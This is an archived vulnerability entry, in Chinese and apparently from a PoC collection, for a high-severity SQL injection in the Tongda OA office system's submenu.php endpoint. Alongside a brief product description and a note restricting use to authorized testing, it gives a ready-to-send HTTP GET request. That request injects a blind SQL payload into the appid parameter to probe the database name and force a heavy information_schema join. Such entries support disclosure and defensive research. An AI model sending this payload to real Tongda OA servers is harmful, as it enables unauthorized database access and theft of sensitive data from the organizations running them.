---
title: 通达OA系统submenu.php存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 通达
product: 通达OA
published: '2021-04-28'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2021-2450.html
biupoc_url: https://poc.biu.life/ti/a1vZSznynV0VTUvw85zs3kl9MEDMRbTZ9H3d7dR1Fnt-rIYVeK19WNJlqf1UxJsZLITRul04Mk0SUoj-U_laCQQutiZAdICn-A
references:
- https://www.ddpoc.com/DVB-2021-2450.html
---

# 通达OA系统submenu.php存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/a1vZSznynV0VTUvw85zs3kl9MEDMRbTZ9H3d7dR1Fnt-rIYVeK19WNJlqf1UxJsZLITRul04Mk0SUoj-U_laCQQutiZAdICn-A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：通达OA
- **收录日期**：2021-04-28
- **PoC 状态**：Public

## 描述

通达OA系统代表了协同OA的先进理念,16年研发铸就成熟OA产品,协同OA软件行业唯一央企团队研发,多次摘取国内OA软件金奖,拥有2万多家正式用户,8万多家免费版用户,超过500万终端用户。通达OA系统s***u.php存在SQL注入漏洞，攻击者可利用漏洞获取网站敏感信息。

## PoC

```http
GET /pda/appcenter/submenu.php?appid=1%20and%20(substr(DATABASE(),1,1))=char(116)%20and%20(select%20count(*)%20from%20information_schema.columns%20A,information_schema.columns%20B)
userid_flash=214eUQYFUgECBFQJVFcHCwADVlIOVAIDAgBUAlQJ HTTP/1.1
```

独立文件：[`pocs/2021/2021_通达oa系统submenu-php存在sql注入漏洞.http`](../../pocs/2021/2021_通达oa系统submenu-php存在sql注入漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2021-2450.html
